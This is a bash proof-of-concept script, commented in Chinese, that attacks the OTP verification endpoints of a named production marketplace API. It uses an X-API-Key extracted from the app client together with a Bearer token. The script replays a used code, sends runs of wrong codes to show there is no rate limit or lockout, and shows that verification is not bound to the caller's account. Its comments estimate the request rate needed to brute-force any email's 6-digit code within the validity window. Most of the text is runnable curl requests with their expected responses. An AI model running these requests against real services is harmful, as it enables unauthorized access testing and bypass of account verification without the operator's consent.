#!/usr/bin/env bash
# =====================================================================
# OnePlace marketplace-api：账户验证 OTP 校验三重缺陷
#   ① 验证成功不消费/不作废 —— 同一 6 位码 20 分钟内可无限重放
#   ② 零尝试次数限制 / 零锁定 / 零延迟惩罚 —— 连续错码后真码仍有效
#   ③ 校验键仅为 (code, email)，与调用者 Bearer 账号完全解绑
# 入口：POST /app/api/v1/account-verification/{request-otp,verify-otp}
# 归类：auth-validate control（凭据强度验证缺陷）
# 同族参考：kb#1095（同站 registration/* 的 isoCode / phoneNumber 零校验）
# =====================================================================
#
# ---------- 前置条件 ----------
# 1) 一枚能过网关的 X-API-Key：App 客户端内置常量（dart-heap 明文 / 抓包），不是账号凭据
# 2) 任一有效账号的 Bearer access token（注册免费，见 kb#1095 的注册链）
# 3) 一个自己能收信的邮箱（mail.tm 即可）
# 4) 全程 curl --noproxy '*' 直连；走本机代理会得到 403/代理页（最常见假阴性）
# 5) 节奏：包间 >=0.5s；mail.tm 轮询间隔 >=3s；验证码窗口 20 分钟
#
# ---------- 判定标准 ----------
# A) 成功不消费：同一 (code,email) 连续 4 次 verify-otp 均 200 / 171B
#    reason=OTP_VERIFICATION_SUCCESS，去掉 timestamp 后响应体 md5 全等
# B) 无频率限制：连续 10 个错码全部 400 / 196B reason=OTP_INVALID，同 md5，
#    无 429、无锁定文案、耗时 0.58~1.66s 无 tarpit；紧接真码仍 200
# C) 与调用者解绑：码属于「未注册、且不属于当前 Bearer 账号」的邮箱，
#    用该 Bearer verify 仍 200；同真码 + 他人 email / 不带 email -> 400 OTP_INVALID
#    => 校验键是 (code,email) 二元组，与 Bearer 的 sub 无关
#
# ---------- 已证否 / 别浪费时间 ----------
# * 仅 X-API-Key 不带 Bearer -> 401 / 174B "Access token is required"（门层不是匿名面）
# * code 非 6 字符 -> 400 / 217B data.code="OTP must be 6 characters long"
# * 缺 code -> 400 / 203B data.code="OTP is required"（校验只到长度/必填）
# * 6 位非数字（如 ABCDEF）-> 400 / 196B OTP_INVALID（字符集未限数字，进的是真实业务比较）
# * 验证结果不落成任何账号属性：GET /app/api/v1/profile 前后 200 / 444B 且 md5 全等、
#   data 无 emailVerified/phoneVerified 字段 -> 当前不能兑现为账号接管
#
# ---------- 影响边界（别夸大）----------
# 6 位纯数字 10^6 空间 + 20 分钟窗口 + 零延迟惩罚 + 成功后不消费：
# 单线程 0.6s/发约需 7 天，但服务端对错码零计数零惩罚，多连接并发 ~833 req/s
# 即可在窗口内覆盖 10^6 空间，从而猜中任意邮箱的验证码。
# 更关键的是「可重放」：任何一次码泄露（邮件转发、日志、代理）的利用窗口
# 由一次性变为 20 分钟内无限次。
# =====================================================================
set -u

BASE='https://marketplace-api.oneplace-platform.com'
KEY='<REDACTED>'                 # 替换为目标内置/泄露的 X-API-Key
AT='<自有账号 Bearer access token>'
EMAIL="${EMAIL:-<自建邮箱>}"      # 任意可控收件邮箱（mail.tm 自建）

J='Content-Type: application/json'
api(){ curl -sS --noproxy '*' -m 30 -w '\n[HTTP %{http_code} %{size_download}B]\n' "$@"; }
body_md5(){ sed -E 's/"timestamp":[0-9]+//g' | md5sum | cut -d' ' -f1; }

# --- 0) 门层自证：只带 key 不带 Bearer 应 401/174B ---
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "$J" --data-binary '{"code":"000000","email":"x@example.com"}'
# 期望：HTTP 401 {"message":"Access token is required"} / 174B

# --- 1) 申请邮箱 OTP ---
api -X POST "$BASE/app/api/v1/account-verification/request-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"verificationMethod\":\"EMAIL\",\"email\":\"$EMAIL\",\"deviceInfo\":\"artex-probe\"}"
# 期望：HTTP 200 / 179B {"code":"200","reason":"OTP_EMAIL_SENT","status":"OTP Sent",...}
# 注意：对已注册邮箱会回 409 USER_ALREADY_EXISTS（账户存在性 oracle，价值有限）

# --- 2) 到邮箱取码（mail.tm 示例）---
# TOKEN=$(curl -sS --noproxy '*' -X POST https://api.mail.tm/token -H "$J" \
#   -d '{"address":"'"$EMAIL"'","password":"<REDACTED>"}' | jq -r .token)
# curl -sS --noproxy '*' https://api.mail.tm/messages -H "Authorization: Bearer $TOKEN" | jq -r '.[].id' | head -1
# curl -sS --noproxy '*' "https://api.mail.tm/messages/<id>" -H "Authorization: Bearer $TOKEN" | jq -r .text
CODE='<邮件正文 Your Verification Code 后的 6 位>'

# --- 3) 阴性基线：错码 ---
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"code\":\"000000\",\"email\":\"$EMAIL\"}"
# 期望：HTTP 400 / 196B {"reason":"OTP_INVALID","message":"Invalid or expired verification code..."}

# --- 4) 真码通过（第 1 次）---
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"code\":\"$CODE\",\"email\":\"$EMAIL\"}"
# 期望：HTTP 200 / 171B {"reason":"OTP_VERIFICATION_SUCCESS","status":"OTP Verified",...}

# --- 5) 【缺陷①】同一码再重放 3 次，应全部 200 且响应体同构 ---
for i in 1 2 3; do
  api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
    -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
    --data-binary "{\"code\":\"$CODE\",\"email\":\"$EMAIL\"}" ; sleep 0.5
done
# 判据：4 次全部 200/171B，去 timestamp 后 md5 全等 => 成功后不消费

# --- 6) 【缺陷②】连续 10 个错码，看有无 429/锁定/延迟抬升 ---
for i in 0 1 2 3 4 5 6 7 8 9; do
  api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
    -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
    --data-binary "{\"code\":\"11111$i\",\"email\":\"$EMAIL\"}" ; sleep 0.5
done
# 期望：10 次全部 400/196B OTP_INVALID、md5 全等、无 429

# --- 7) 紧接真码：应仍成功（证明错码累计不作废、不锁定）---
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"code\":\"$CODE\",\"email\":\"$EMAIL\"}"
# 期望：HTTP 200 OTP_VERIFICATION_SUCCESS

# --- 8) 【缺陷③】解绑验证：换一个与 Bearer 账号无关的新邮箱，
#        用该账号（sub 不同）的 Bearer 去 verify，应 200 ---
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"code\":\"<另一邮箱收到的码>\",\"email\":\"<另一自建邮箱>\"}"

# --- 9) 阴性对照：同真码 + 他人 email / 不带 email -> 400 OTP_INVALID ---
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"code\":\"$CODE\",\"email\":\"someoneelse999@example.com\"}"
api -X POST "$BASE/app/api/v1/account-verification/verify-otp" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H "$J" \
  --data-binary "{\"code\":\"$CODE\"}"
# 两条均 400 / 196B OTP_INVALID => email 是校验键的一部分

# --- 10) 不夸大的证明：验证态不进入账号属性 ---
api "$BASE/app/api/v1/profile" -H "Authorization: Bearer $AT" -H "X-API-Key: $KEY"
# 验证成功前后各跑一次：200 / 444B，去 timestamp 后 md5 全等，data 无 emailVerified 字段